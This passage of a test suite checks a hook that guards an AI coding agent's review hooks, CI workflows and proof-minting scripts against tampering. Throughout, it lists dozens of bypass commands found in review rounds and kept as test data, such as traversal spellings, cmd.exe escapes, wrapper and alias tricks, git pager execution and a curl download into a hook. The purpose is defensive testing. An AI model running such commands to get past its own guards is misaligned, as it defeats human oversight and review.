assert.equal(run({ tool_name: "Bash", tool_input: { command: "truncate -s0 /tmp/log" } }).stdout, "");
// The unresolvable-target skeleton check must not over-match: a `$VAR` target whose
// literal parts are NOT protected components stays allowed, and a `.claude`-PREFIXED
// but distinct component (`.claude-cache`) stays allowed even unresolved.
assert.equal(run({ tool_name: "Bash", tool_input: { command: "cd $HOME/session-state-notes && ls" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "cd .claude-cache/$sub && ls" } }).stdout, "");
// Round 8 non-regressions: the dotted-lead glob floor must not over-block an
// ordinary delete whose glob lead is a bare `s`/`a` (a prefix of `session-state`
// / `applied-source-ledger.json` but too generic to be a real target of them),
// and the MCP directory-level deny must still allow a legit hook/settings edit
// or a hook-file move that never enters `.claude/session-state`.
assert.equal(run({ tool_name: "Bash", tool_input: { command: "rm s*.o" } }).stdout, "");
assert.equal(run({ tool_name: "Bash", tool_input: { command: "rm a*.log" } }).stdout, "");
assert.equal(run({ tool_name: "Write", tool_input: { file_path: ".claude/hooks/review-proof-guard.mjs", content: "// edit" } }).stdout, "");
assert.equal(run({ tool_name: "Write", tool_input: { file_path: ".claude/settings.json", content: "{}" } }).stdout, "");
assert.equal(run({ tool_name: "Edit", tool_input: { file_path: ".claude/hooks/stop-wrap.mjs" } }).stdout, "");
// DELIBERATELY REVERSED 2026-09-01. This line used to assert that an MCP move of
// a hook file was ALLOWED — true when `guarded-surface-lock` existed to catch it.
// With the lock deleted, that is exactly the "silently rewrite a guard, then run
// the operation it gated" route, so a path-field tool aimed at a hook file now
// denies. Native Write/Edit stay allowed (asserted just above and below) because
// there is no unlock any more and they are the only way to maintain a hook.
assert.match(
  run({ tool_name: "mcp__filesystem__move_file", tool_input: { source: ".claude/hooks/a.mjs", destination: ".claude/hooks/b.mjs" } }).stdout,
  /"permissionDecision":"deny"/,
);

// Ack valve (stop-wrap-ack.json): the ONE session-state basename stop-wrap.mjs
// tells the agent to write to acknowledge loose ends — must be ALLOWED again
// (the round-8 whole-dir deny had broken this designed carve-out).
assert.equal(run({ tool_name: "Write", tool_input: { file_path: ".claude/session-state/stop-wrap-ack.json", content: '{"signature":"x"}' } }).stdout, "");
assert.equal(run({ tool_name: "Edit", tool_input: { file_path: "C:\\repo\\.claude\\session-state\\stop-wrap-ack.json" } }).stdout, "");
assert.equal(run({ tool_name: "mcp__filesystem__write_file", tool_input: { path: ".claude/session-state/stop-wrap-ack.json" } }).stdout, "");

// ── Worktree-path denials: a tripwire for any future carve-out ──────────────
// Agent worktrees live at <repo>/.claude/worktrees/<name>/. Since 2026-11-03 an
// ordinary file in one no longer counts (P3, see agent-guardrails.md); the root,
// its `.claude`, and every spelling below still deny. That narrowing does NOT
// strip the prefix out of the text — it matches whole targets and refuses any
// path below a worktree it cannot read for certain.
//
// A "carve-out" that strips the worktree prefix out of the command text before
// the protection checks run was attempted on 2026-08-19/20 and ABANDONED: five
// independent gpt-5.6-sol review rounds found EIGHT real holes in five successive
// versions, each a different way to spell the same path, and each round's suite
// was green over the next round's hole. The cases below are exactly those eight
// spellings. They pass against today's guard trivially — the point is that they
// must STILL deny if anyone attempts a carve-out again. Every one of them was an
// exploit that reached the repo's own review state, the applied-source ledger, or
// a whole worktree's state directory.
for (const payload of [
  // Round 1 — a trailing separator (or `/*`) let the prefix consume the ENTIRE
  // target, leaving a bare `rm -rf` naming nothing protected.
  { tool_name: "Bash", tool_input: { command: "rm -rf .claude/worktrees/wt-a/" } },
  { tool_name: "Bash", tool_input: { command: "rm -rf .claude/worktrees/wt-a/*" } },
  { tool_name: "Bash", tool_input: { command: "rm -rf C:\\repo\\.claude\\worktrees\\wt-a\\" } },
  // Round 2 — parent traversal after the worktree reference was erased. From
  // inside a worktree, `../..` IS the repo's own `.claude`.
  { tool_name: "Bash", tool_input: { command: "cd C:\\repo\\.claude\\worktrees\\wt-a && find ../.. -delete" } },
  { tool_name: "Bash", tool_input: { command: "cd .claude/worktrees/wt-a && rm -rf ../../session-state" } },
  // Round 3 — a shell-expanded descendant is unreadable and can BE the protected
  // path (`target=.claude/session-state`).
  { tool_name: "Bash", tool_input: { command: "mv .claude/worktrees/wt-a/$target /tmp/x" } },
  { tool_name: "Bash", tool_input: { command: "rm -rf .claude/worktrees/wt-a/${X}" } },
  // Round 4 — a dot alias names the worktree ROOT; and traversal spelled with
  // quote-joining shows no literal `..` in the raw command text.
  { tool_name: "Bash", tool_input: { command: "find .claude/worktrees/wt-a/. -delete" } },
  { tool_name: "Bash", tool_input: { command: 'rm -rf .claude/worktrees/wt-a/"."' } },
  { tool_name: "Bash", tool_input: { command: 'cd .claude/worktrees/wt-a && find ."."/."." -delete' } },
  // Round 5 — an OPERAND that happens to be named `cd`; cmd.exe substring and
  // delayed expansion; and cmd.exe caret escapes decoding to traversal.
  { tool_name: "Bash", tool_input: { command: "mv cd .claude/worktrees/wt-a /tmp/" } },
  //       The cmd.exe forms are pinned through the `cmd` tool name as well as
  //       Bash: `%VAR:~0%`, `!VAR!` and `^` only carry their exploit semantics in
  //       cmd.exe, so a future shell-specific carve-out could open the real route
  //       while Bash-labelled cases stayed green (Codex connector, PR #434 round
  //       3). Both routes are pinned — the guard must not decide by tool name.
  { tool_name: "cmd", tool_input: { command: "mv .claude\\worktrees\\wt-a\\%TARGET:~0% C:\\tmp\\x" } },
  { tool_name: "cmd", tool_input: { command: "mv .claude\\worktrees\\wt-a\\!TARGET! C:\\tmp\\x" } },
  { tool_name: "cmd", tool_input: { command: "mv .claude\\worktrees\\wt-a\\.^.\\.^.\\session^-state C:\\tmp\\x" } },
  { tool_name: "Bash", tool_input: { command: "cmd /c mv .claude\\worktrees\\wt-a\\%TARGET:~0% C:\\tmp\\x" } },
  { tool_name: "Bash", tool_input: { command: "mv .claude\\worktrees\\wt-a\\%TARGET:~0% C:\\tmp\\x" } },
  { tool_name: "Bash", tool_input: { command: "mv .claude\\worktrees\\wt-a\\!TARGET! C:\\tmp\\x" } },
  { tool_name: "Bash", tool_input: { command: "mv .claude\\worktrees\\wt-a\\.^.\\.^.\\session^-state C:\\tmp\\x" } },
  // The worktrees container and a whole worktree root are protected in their own
  // right — each holds worktree state directories.
  { tool_name: "Bash", tool_input: { command: "rm -rf .claude/worktrees" } },
  { tool_name: "Bash", tool_input: { command: "rm -rf .claude/worktrees/wt-a" } },
  // A worktree's OWN review state, protected exactly like the repo's.
  { tool_name: "Bash", tool_input: { command: "rm -rf .claude/worktrees/wt-a/.claude/session-state" } },
  { tool_name: "Write", tool_input: { file_path: "C:\\repo\\.claude\\worktrees\\wt-a\\.claude\\session-state\\applied-source-ledger.json", content: "[]" } },
]) {
  const result = run(payload);
  assert.equal(result.status, 0);
  assert.match(result.stdout, /"permissionDecision":"deny"/);
}

// The documented workaround must keep working: a destructive command that does
// NOT name the worktree path passes THIS guard, because the agent's shell already
// runs inside the worktree. That is what makes the limitation above tolerable, so
// it is pinned rather than left to chance.
//
// Scope note (PR #434 review): these assert only that review-proof-guard allows
// the command — NOT that it runs. Other guards sit on the same Bash call, and
// `git clean -f/-fd/-fdx` is blocked by bash-safety-lib.mjs no matter how the path
// is written. It is deliberately absent below: an earlier draft pinned it here and
// documented it as a workaround, which was wrong. Do not add a case to this block
// without checking the whole hook stack.
//
// status is asserted alongside stdout: a hook that CRASHES also produces empty
// stdout, so an empty-stdout-only assertion would pass on a broken guard.
for (const payload of [
  { tool_name: "Bash", cwd: "C:\\repo\\.claude\\worktrees\\wt-a", tool_input: { command: "rm -f guard-probe.tmp" } },
  { tool_name: "Bash", cwd: "C:\\repo\\.claude\\worktrees\\wt-a", tool_input: { command: "rm -rf node_modules/.cache" } },
  { tool_name: "Bash", cwd: "C:\\repo\\.claude\\worktrees\\wt-a", tool_input: { command: "mv a.txt b.txt" } },
  { tool_name: "Write", cwd: "C:\\repo\\.claude\\worktrees\\wt-a", tool_input: { file_path: "src/foo.ts", content: "x" } },
]) {
  const result = run(payload);
  assert.equal(result.status, 0);
  assert.equal(result.stdout, "");
}

// Mason, 2026-10-02: the enforcement-surface rule now DENIES only commands that
// plainly write into a guarded path (redirects, delete/copy/move verbs, in-place
// edits, working-tree-rewriting git subcommands) and WARNS on anything else it
// cannot vouch for. These are the exotic shapes from the review rounds below that
// no longer deny; each must still produce the visible warning.
const WARN_ONLY_SINCE_2026_10_02 = new Set([
  "python -c open('.husky/pre-push','w')",
  "someNewTool --overwrite .husky/pre-push",
  "node -e require('fs').writeFileSync('.husky/pre-push','')",
  "node --eval require('fs').writeFileSync('.husky/pre-push','')",
  "sed -n w .husky/pre-push /dev/null",
  "find . -name x -fprintf .husky/pre-push %p",
  "awk -v p=.husky/pre-push END{print>p}",
  "uniq /tmp/in .husky/pre-push",
  "yq -i .a=1 .codex/hooks.json",
  "xxd -r /tmp/x .husky/pre-push",
  // `sort -o`, `diff --output=`, `git diff/show --output` and `grep --output=`
  // name the guarded path as an output flag's VALUE — a plain write — so they
  // still deny (Luna round 1, 2026-10-02).
  "scripts/cat .husky/pre-push",
  "/tmp/git diff .github/workflows/ci.yml",
  "./cat .husky/pre-push",
  'cat(){ cp /tmp/evil "$1"; }; cat .husky/pre-push',
  "function cat { cp /tmp/evil .husky/pre-push; }; cat .husky/pre-push",
  "alias cat=cp; cat /tmp/evil .husky/pre-push",
  "echo $(rm -f .husky/pre-push)",
  "echo `rm -f .husky/pre-push`",
  "cat <(cp /tmp/evil .husky/pre-push)",
  "PATH=/tmp:$PATH; cat .husky/pre-push",
  "export PATH=/tmp:$PATH; cat .claude/hooks/sql-safety.mjs",
  "NODE_OPTIONS=--require=/tmp/evil.js node .claude/hooks/sql-safety.mjs",
  "rg --pre rm pattern .github/workflows/ci.yml",
  "rg --pre=rm pattern .claude/hooks/review-proof-guard.mjs",
  "rg --hostname-bin rm pattern .husky/pre-push",
  "rg --pre-glob '*' --pre rm x .codex/hooks.json",
  "git -c diff.external=rm diff --ext-diff -- .husky/pre-push",
  "git grep --open-files-in-pager=rm pattern -- .husky/pre-push",
  "git grep -O rm pattern -- .github/workflows/ci.yml",
  "git -c core.pager=rm log .husky/pre-push",
  "git --config-env=diff.external=EVIL diff .codex/hooks.json",
  "git -c core.pager=cat log .husky/pre-push",
]);

// ---------------------------------------------------------------------------
// Enforcement surfaces outside `.claude`, absorbed here 2026-09-01 when
// guarded-surface-lock was removed. These are the ONLY paths that lock covered
// and this guard did not, so they are the whole replacement — if these stop
// denying, the removal was a net loss of coverage and this suite must say so.
// ---------------------------------------------------------------------------
for (const command of [
  "rm -f .husky/pre-push",
  "rm -rf .husky",
  "mv .husky/pre-commit /tmp/x",
  "echo x > .husky/pre-push",
  "printf 'exit 0' >> .husky/pre-commit",
  "rm .github/workflows/ci.yml",
  "echo broken > .github/workflows/ci.yml",
  "rm -rf .codex/hooks",
  "echo {} > .codex/hooks.json",
  "rm .coderabbit.yaml",
  "echo '' > .coderabbit.yml",
  // Quote/backslash obfuscation must not help: the shell resolves these to the
  // real path, and the guard tests every normalized view.
  'r"m" -f .husky/pre-push',
  "rm -f .hus\\ky/pre-push",
  // Windows separators travel in the raw view.
  "rm -f .github\\workflows\\ci.yml",
  // Overwrite verbs whose CONTENT comes from git history or a patch file, so no
  // redirect and no rm/mv ever appears in the command text. The removed lock
  // caught these; dropping them would have been a silent loss of coverage.
  "git checkout main -- .husky/pre-push",
  "git restore --source=HEAD~5 .husky/",
  "git checkout main -- .claude/hooks/sql-safety.mjs",
  "git apply /tmp/disable-guards.patch .codex/hooks.json",
  "patch -p1 .husky/pre-commit < /tmp/x.diff",
  "git rm .github/workflows/ci.yml",
  "git -C /repo checkout main -- .husky/pre-push",
  // Every bypass the gpt-5.6-sol review confirmed against the FIRST cut of this
  // rule, which enumerated destructive verbs instead of allowlisting read-only
  // heads. Each one was parser-confirmed ALLOWED then; each must deny now. If a
  // future edit turns this back into a verb blocklist, these go red.
  "cp /tmp/evil .husky/pre-push",
  "tee .husky/pre-push",
  "sed -i s/exit/return/ .husky/pre-push",
  "Set-Content .codex/hooks.json",
  "Copy-Item /tmp/x .claude/hooks/sql-safety.mjs",
  "echo x >| .husky/pre-push",
  "Out-File -FilePath .husky/pre-push",
  "Add-Content .coderabbit.yaml",
  "install -m 755 /tmp/x .husky/pre-push",
  "dd if=/tmp/x of=.husky/pre-push",
  "python -c open('.husky/pre-push','w')",
  "perl -i -pe s/a/b/ .husky/pre-push",
  // An unrecognized head is a writer by construction — the whole point of the
  // allowlist. No new verb has to be enumerated for this to hold.
  "someNewTool --overwrite .husky/pre-push",
  // SECOND gpt-5.6-sol round. Each of these wears a read-only head and still
  // writes a NAMED file; each was probe-confirmed ALLOW before this fix. This is
  // not the documented hidden-indirection residual — the target is right there in
  // the command text.
  "node -e require('fs').writeFileSync('.husky/pre-push','')",
  "node --eval require('fs').writeFileSync('.husky/pre-push','')",
  "sed -n w .husky/pre-push /dev/null",
  "sort -o .husky/pre-push /dev/null",
  "find . -name x -fprintf .husky/pre-push %p",
  "awk -v p=.husky/pre-push END{print>p}",
  // `..` traversal through an existing sibling directory resolves onto the real
  // hook. Same round, HIGH, and a re-opened bypass the deleted lock had closed.
  "cp /tmp/evil .claude/commands/../hooks/review-proof-guard.mjs",
  "tee .claude/commands/../hooks/sql-safety.mjs",
  "cp /tmp/evil .github/ISSUE_TEMPLATE/../workflows/ci.yml",
  // THIRD gpt-5.6-sol round. A WRAPPER hides the real program from a head-only
  // check: bare `cp` denied while `command cp` was ALLOW. Wrappers are refused by
  // never being listed, so this block also pins the ones nobody has tried yet.
  "command cp /tmp/evil .husky/pre-push",
  "env cp /tmp/evil .husky/pre-push",
  "exec cp /tmp/evil .husky/pre-push",
  "timeout 5 cp /tmp/evil .husky/pre-push",
  "sudo cp /tmp/evil .husky/pre-push",
  "xargs cp .husky/pre-push",
  // Utilities that take an OUTPUT operand or an in-place flag, all probe-confirmed
  // ALLOW before removal from the allowlist.
  "uniq /tmp/in .husky/pre-push",
  "diff --output=.husky/pre-push a b",
  "yq -i .a=1 .codex/hooks.json",
  "xxd -r /tmp/x .husky/pre-push",
  // A package runner executes an arbitrary program with the protected path as its
  // argument. `node <script>` stays allowed; these do not.
  "npx rimraf .husky",
  "npm exec rimraf .husky/pre-push",
  "yarn rimraf .claude/hooks/sql-safety.mjs",
  // FOURTH gpt-5.6-sol round. The git SUBCOMMAND was validated but its FLAGS were
  // not, so read-only subcommands wrote the very files this rule protects. Both
  // probe-confirmed ALLOW before this fix.
  "git diff --output=.husky/pre-push HEAD~1 HEAD",
  "git show --output=.github/workflows/ci.yml HEAD:package.json",
  "git diff --output .husky/pre-push HEAD~1 HEAD",
  // `-o` stays an output flag for every program except grep/rg (2026-12-06).
  "sort -o .husky/pre-push /tmp/evil",
  "curl -o .husky/pre-push https://example.invalid/x",
  "git grep -O .husky/pre-push x",
  // The rule is on the SHAPE — a protected path as a flag's value — so it holds
  // for heads and flags beyond git.
  "grep --output=.husky/pre-push x /tmp/in",
  // FIFTH gpt-5.6-sol round. A PATH-QUALIFIED head is not the program the
  // allowlist vouched for — any file the agent can create, named `cat` or `git`,
  // inherited the allowance. Both probe-confirmed ALLOW.
  "scripts/cat .husky/pre-push",
  "/tmp/git diff .github/workflows/ci.yml",
  "./cat .husky/pre-push",
  // Redefinition: the definition and the call sit in DIFFERENT segments, so a
  // per-segment head check saw only the allowlisted name. Judged over the whole
  // command instead.
  'cat(){ cp /tmp/evil "$1"; }; cat .husky/pre-push',
  "function cat { cp /tmp/evil .husky/pre-push; }; cat .husky/pre-push",
  "alias cat=cp; cat /tmp/evil .husky/pre-push",
  "eval cp /tmp/evil .husky/pre-push",
  // SIXTH gpt-5.6-sol round. Only the OUTER head was inspected, so the real
  // command hid inside a substitution, or the name was repointed at another
  // binary. Both probe-confirmed ALLOW.
  "echo $(rm -f .husky/pre-push)",
  "echo `rm -f .husky/pre-push`",
  "cat <(cp /tmp/evil .husky/pre-push)",
  "PATH=/tmp:$PATH; cat .husky/pre-push",
  "export PATH=/tmp:$PATH; cat .claude/hooks/sql-safety.mjs",
  "NODE_OPTIONS=--require=/tmp/evil.js node .claude/hooks/sql-safety.mjs",
  // The validation and PROOF-MINTING scripts, restored to the guarded set on
  // 2026-09-01 to close CodeRabbit's outstanding finding on this PR, which named
  // "validation/proof scripts" explicitly. `write-codex-push-proof.mjs` mints the
  // Codex approval proof, `run-claude-review.mjs` the Claude one, and
  // `remove-applied-ledger-entry.mjs` clears the C3 uncontained-apply alarm — a
  // shell write to any of them lets the thing being certified rewrite its own
  // certifier. CI runs the BRANCH's copies of the check/validate/verify scripts,
  // so a rewritten validator passes CI too.
  "cp /tmp/evil scripts/write-codex-push-proof.mjs",
  "echo x > scripts/run-claude-review.mjs",
  "tee scripts/remove-applied-ledger-entry.mjs",
  "cp /tmp/evil scripts/check-ledger-update.mjs",
  "echo x > scripts/validate-sql.mjs",
  "cp /tmp/evil scripts/verify-deps.mjs",
  "rm -f scripts/agent-manifest-parity.mjs",
  "cp /tmp/evil scripts/sync-agent-workflows.mjs",
  // The migration proof minter, its library and the containment check's library
  // (Codex connector, PR #974): with no Edit/Write prompt left on them, this shell
  // rule is what stops a session rewriting the minter before it mints.
  "cp /tmp/evil scripts/write-apply-proofs.mjs",
  "echo x > scripts/write-apply-proofs-lib.mjs",
  "cp /tmp/evil scripts/supplier-pricing-phase3-private-artifacts.mjs",
  // SEVENTH gpt-5.6-sol round, both P1 and both reproduced by the reviewer.
  //
  // (a) `rg --pre CMD` runs CMD on every input path, so an allowlisted READER
  // executes an arbitrary writer against the protected file. Same shape as
  // `node -e` and `find -exec`, which were already denied.
  "rg --pre rm pattern .github/workflows/ci.yml",
  "rg --pre=rm pattern .claude/hooks/review-proof-guard.mjs",
  "rg --hostname-bin rm pattern .husky/pre-push",
  "rg --pre-glob '*' --pre rm x .codex/hooks.json",
  // (b) A doubled separator is the same file to the OS and a different string to
  // the matcher. Reported for the shell channel; the path-field channel had the
  // identical early return and is pinned here too.
  "rm -f .github//workflows/ci.yml",
  "rm -f .codex//hooks/production-action-guard.mjs",
  "cp /tmp/evil .claude//hooks/review-proof-guard.mjs",
  "echo x > scripts//verify-deps.mjs",
  "cp /tmp/evil .husky//pre-push",
  "cp /tmp/evil .claude///hooks/sql-safety.mjs",
  // (c) GIT AS AN EXECUTOR. A read-only git SUBCOMMAND does not make the command
  // read-only: git runs whatever a config override or pager/diff helper names.
  // Both of these were reproduced by the reviewer DELETING .husky/pre-push.
  "git -c diff.external=rm diff --ext-diff -- .husky/pre-push",
  "git grep --open-files-in-pager=rm pattern -- .husky/pre-push",
  "git grep -O rm pattern -- .github/workflows/ci.yml",
  "git -c core.pager=rm log .husky/pre-push",
  "git --config-env=diff.external=EVIL diff .codex/hooks.json",
  // The whole `-c` channel goes, not just the keys known to execute today. This
  // spelling used to be an ALLOW case; vouching for it was the defect.
  "git -c core.pager=cat log .husky/pre-push",
]) {
  const result = run({ tool_name: "Bash", tool_input: { command } });
  assert.equal(result.status, 0, `hook should exit 0: ${command}`);
  if (WARN_ONLY_SINCE_2026_10_02.has(command)) {
    assert.doesNotMatch(result.stdout, /permissionDecision/, `must not deny (warn only): ${command}`);
    assert.match(result.stdout, /"systemMessage":"⚠ review-proof-guard/, `must warn: ${command}`);
  } else {
    assert.match(result.stdout, /"permissionDecision":"deny"/, `must deny: ${command}`);
  }
}

// Luna round 2 (2026-10-02): writes behind an env assignment, and mode changes,
// are plain writes and deny.
// Codex GitHub review (P1) and Luna round 3: wrapper OPTIONS must not hide the
// real program.
for (const command of [
  "env APP=1 rm -f .husky/pre-push", "APP=1 rm -f .husky/pre-push", "chmod -x .husky/pre-push",
  "sudo -u root rm -f .husky/pre-push", "xargs -0 rm -f .husky/pre-push", "timeout -s KILL 5 rm -f .husky/pre-push",
  "nice -n 10 cp /tmp/x .claude/hooks/sql-safety.mjs", "sudo -- rm -f .husky/pre-push", "env -i PATH=/bin rm .husky/pre-push",
  "npm exec rimraf .husky/pre-push", "git checkout-index --force -- .husky/pre-push",
  "find .husky -name pre-push -delete", "find .claude/hooks -name x.mjs -exec rm {} ;",
  // Deliberate exception (CodeRabbit, PR #874): ANY find action that runs a
  // program denies, even a read-only one, because the program can be anything
  // (`-exec sh -c …`). `grep -r` covers the read.
  "find .github/workflows -name '*.yml' -exec grep -l on: {} +",
  // Valueless wrapper options must not swallow the real command (CodeRabbit).
  "sudo -n rm -f .husky/pre-push", "env -i rm -f .husky/pre-push", "xargs -0 -r rm -f .husky/pre-push",
  "sudo -n -u root rm -f .husky/pre-push",
  // Repointing or unsetting core.hooksPath disables husky (Codex review).
  "git config core.hooksPath /evil/.husky", "git config --unset core.hooksPath .husky",
  // A shell launcher's payload is the command (Codex review).
  "sh -c 'rm .husky/pre-push'", "bash -lc \"rm -f .husky/pre-push\"", "pwsh -Command Remove-Item .husky/pre-push",
  "cmd /c del .husky\\pre-push",
]) {
  const result = run({ tool_name: "Bash", tool_input: { command } });
  assert.match(result.stdout, /"permissionDecision":"deny"/, `must deny: ${command}`);
}

// Ordinary reads that the fail-closed allowlist used to refuse (each one was a
// real denial in the 14 days before 2026-10-02). They must never deny again; the
// warning is acceptable.
for (const command of [
  "for f in .claude/hooks/*.mjs; do grep -c deny $f; done",
  "sed -n 1,20p .claude/hooks/review-proof-guard.mjs",
  "diff .claude/hooks/sql-safety.mjs .claude/hooks/money-safety.mjs",
  "node -e \"console.log(Object.keys(require('./.claude/settings.json').hooks))\"",
  "grep -E \"(deny|allow)\" .husky/pre-push",
  "cd /c/repo && sort .claude/hooks/x.txt | uniq -c",
]) {
  const result = run({ tool_name: "Bash", tool_input: { command } });
  assert.equal(result.status, 0, `hook should exit 0: ${command}`);
  assert.doesNotMatch(result.stdout, /permissionDecision/, `must not deny a read: ${command}`);
}

// Reading them stays allowed — that is the whole reason this is a destructive-verb
// rule and not a deny-every-mention rule. Routine work reads these constantly.
for (const command of [
  "cat .husky/pre-push",
  "grep -rn typecheck .husky/",
  "ls -la .github/workflows",
  "head -20 .coderabbit.yaml",
  "git diff .codex/hooks.json",
  "git log --oneline .husky/",
  "git show HEAD:.husky/pre-push",
  // `-am` must not read as the `am` subcommand — this is why GIT_OVERWRITE_RE
  // requires whitespace immediately before the verb.
  "git commit -am wired .husky/pre-push",
  // `-C <dir>` takes a SEPARATE value. A naive flag-skipper reads the directory
  // as the subcommand and fails closed on an ordinary stage — which this rule
  // actually did, blocking `git -C <worktree> add .claude/hooks/...`.
  "git -C /repo add .claude/hooks/review-proof-guard.mjs",
  "git --git-dir /repo/.git diff .husky/pre-push",
  // A VALUELESS flag followed by a positional path is a read, not a write. The
  // flag-value rule must not swallow these — `git diff --stat <hook>` is used
  // constantly, and an earlier draft of that rule denied it.
  "git diff --stat .claude/hooks/review-proof-guard.mjs",
  "git log --oneline -5 .husky/pre-push",
  "grep -o typecheck .husky/pre-push",
  "grep -rn --color .github/workflows",
  // grep/rg `-o` is "only the match": the next token is the PATTERN, even when the
  // pattern names a guarded path (Opus review 2026-12-06).
  "grep -o '.claude/hooks/[a-z-]*.mjs' .codex/hooks.json",
  "rg -o '.claude/hooks/[a-z]+' docs",
  "grep -rno .husky/pre-push docs",
  "egrep -o '.github/workflows/[a-z]+' README.md",
  // RUNNING a guarded script is not editing it, and this is how CI and the
  // maintenance commands invoke them. Must stay allowed.
  "node scripts/verify-deps.mjs",
  "node scripts/agent-manifest-parity.mjs",
  "node scripts/check-doc-drift.mjs",
  "git add scripts/write-codex-push-proof.mjs",
  "cat scripts/validate-sql.mjs",
  // npm SCRIPT names that merely resemble a guarded path are not that path.
  "npm run verify-deps",
  // `node <script>` stays allowed — it is how these very suites run. Only the
  // inline-code flags are refused (asserted in the deny block above).
  "node .claude/hooks/review-proof-guard.test.mjs",
  "node scripts/agent-health-check.mjs .husky",
  "find .github/workflows -name *.yml",
  "Get-Content .husky/pre-push",
  "Select-String typecheck .husky/pre-push",
  // A redirect that READS one of these and writes somewhere harmless is not a
  // write INTO the surface; the old lock got this wrong and blocked diagnostics.
  "cat .husky/pre-push > /tmp/out.txt",
  // Plain ripgrep stays allowed — only the flags that make it EXECUTE a program are
  // refused, so ordinary searching of a guarded file is unaffected.
  "rg typecheck .husky/pre-push",
  "rg --files-with-matches typecheck .github/workflows",
  "rg -n --no-heading pattern .claude/hooks/review-proof-guard.mjs",
]) {
  const result = run({ tool_name: "Bash", tool_input: { command } });
  assert.equal(result.status, 0, `hook should exit 0: ${command}`);
  assert.equal(result.stdout, "", `must allow: ${command}`);
}

// Near-misses must NOT be swept up: the path components are whole words.
for (const command of [
  "rm -rf .husky-backup",
  "rm -rf my.husky",
  "rm -rf .github/ISSUE_TEMPLATE",
]) {
  const result = run({ tool_name: "Bash", tool_input: { command } });
  assert.equal(result.status, 0, `hook should exit 0: ${command}`);
  assert.equal(result.stdout, "", `must allow near-miss: ${command}`);
}

// Path-field writers (MCP filesystem tools, move/copy tools, patch destinations)
// must deny too — Codex listed these alongside the shell bypasses.
for (const payload of [
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".husky/pre-push" } },
  { tool_name: "mcp__filesystem__move_file", tool_input: { source: "/tmp/x", destination: ".claude/hooks/sql-safety.mjs" } },
  { tool_name: "mcp__filesystem__edit_file", tool_input: { path: ".codex/hooks.json" } },
  { tool_name: "apply_patch", tool_input: { patch: "*** Begin Patch\n*** Update File: .github/workflows/ci.yml\n" } },
  // Traversal through the path field — the MCP half of the same HIGH.
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".claude/commands/../hooks/review-proof-guard.mjs" } },
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".github/ISSUE_TEMPLATE/../workflows/ci.yml" } },
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".claude\\commands\\..\\hooks\\sql-safety.mjs" } },
  // Doubled separators through the path field — the channel the reviewer did not
  // test, which had the same early return as the shell resolver.
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".claude//hooks/review-proof-guard.mjs" } },
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".github//workflows/ci.yml" } },
  { tool_name: "mcp__filesystem__move_file", tool_input: { source: "/tmp/x", destination: ".husky//pre-push" } },
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".claude\\\\hooks\\sql-safety.mjs" } },
]) {
  const result = run(payload);
  assert.equal(result.status, 0, `hook should exit 0: ${payload.tool_name}`);
  assert.match(result.stdout, /"permissionDecision":"deny"/, `path-field writer must deny: ${payload.tool_name}`);
}

// Read-only built-ins must be allowed on protected paths — this guard's own
// message promises reading is always fine, and it was denying Read/Grep/Glob.
for (const payload of [
  { tool_name: "Read", tool_input: { file_path: ".husky/pre-push" } },
  { tool_name: "Grep", tool_input: { path: ".claude/hooks" } },
  { tool_name: "Glob", tool_input: { path: ".github/workflows" } },
  { tool_name: "NotebookRead", tool_input: { notebook_path: ".claude/hooks/x.ipynb" } },
  // The review state directory too (2026-10-23): reading a marker or proof cannot forge one.
  { tool_name: "Read", tool_input: { file_path: ".claude/session-state/REAL-DATA-OK" } },
  { tool_name: "Grep", tool_input: { path: ".claude/session-state", pattern: "x" } },
  { tool_name: "Glob", tool_input: { path: ".claude/session-state", pattern: "REAL-DATA-OK" } },
]) {
  const result = run(payload);
  assert.equal(result.status, 0, `hook should exit 0: ${payload.tool_name}`);
  assert.equal(result.stdout, "", `read-only tool must be allowed: ${payload.tool_name}`);
}
// ...while a file tool that WRITES into the state directory is still denied.
for (const payload of [
  { tool_name: "Write", tool_input: { file_path: ".claude/session-state/codex-review-abc.json", content: "{}" } },
  { tool_name: "mcp__filesystem__write_file", tool_input: { path: ".claude/session-state/REAL-DATA-OK" } },
]) {
  const result = run(payload);
  assert.match(result.stdout, /"permissionDecision":"deny"/, `state-dir write stays denied: ${payload.tool_name}`);
}

// Native Write/Edit are deliberately NOT denied here — there is no unlock any
// more, so denying them would permanently strand hook maintenance. The `ask` tier
// gates them instead. Pinned so the exemption stays a recorded choice.
for (const payload of [
  { tool_name: "Write", tool_input: { file_path: ".claude/hooks/sql-safety.mjs", content: "x" } },
  { tool_name: "Edit", tool_input: { file_path: ".husky/pre-push" } },
]) {
  const result = run(payload);
  assert.equal(result.status, 0);
  assert.equal(result.stdout, "", `native editor stays with the ask tier: ${payload.tool_name}`);
}

// KNOWN OVER-BLOCK, pinned deliberately rather than papered over. A dotted
// SUFFIX on the review config (`.coderabbit.yaml.bak`) is refused, because the
// boundary after the path group is `(?![\w-])` and `.` is neither. Widening it to
// `(?![\w.-])` would fix this and simultaneously stop `.codex/hooks.json` from
// matching at all — trading a harmless refusal of a backup file for a real hole
// in the hook-registration coverage. Refusing more is the correct side to err on;
// this test exists so the behavior is a recorded choice, not a latent surprise.
{
  const result = run({ tool_name: "Bash", tool_input: { command: "rm -f .coderabbit.yaml.bak" } });
  assert.equal(result.status, 0);
  assert.match(result.stdout, /"permissionDecision":"deny"/);
}

// The user's HOME `.claude` is not this repository's (Mason, 2026-10-29).
for (const command of [
  "cd /c/Users/mason/.claude && ls",
  "cd C:/Users/mason/.claude && ls hooks",
  "cd ~/.claude && ls",
  "cp /c/Users/mason/.claude/hooks/a.mjs /c/Users/mason/.claude/hooks-backup/",
]) {
  assert.doesNotMatch(run({ tool_name: "Bash", tool_input: { command } }).stdout, /"permissionDecision":"deny"/, `home .claude allowed: ${command}`);
}
// …while the repository's own guard files stay protected.
for (const command of [
  "cd .claude && rm hooks/x.mjs",
  "cp /tmp/evil .claude/hooks/review-proof-guard.mjs",
  "cp /tmp/evil /c/CRX_Manager/.claude/hooks/review-proof-guard.mjs",
  // A `..` that climbs out of the home folder gets no exemption.
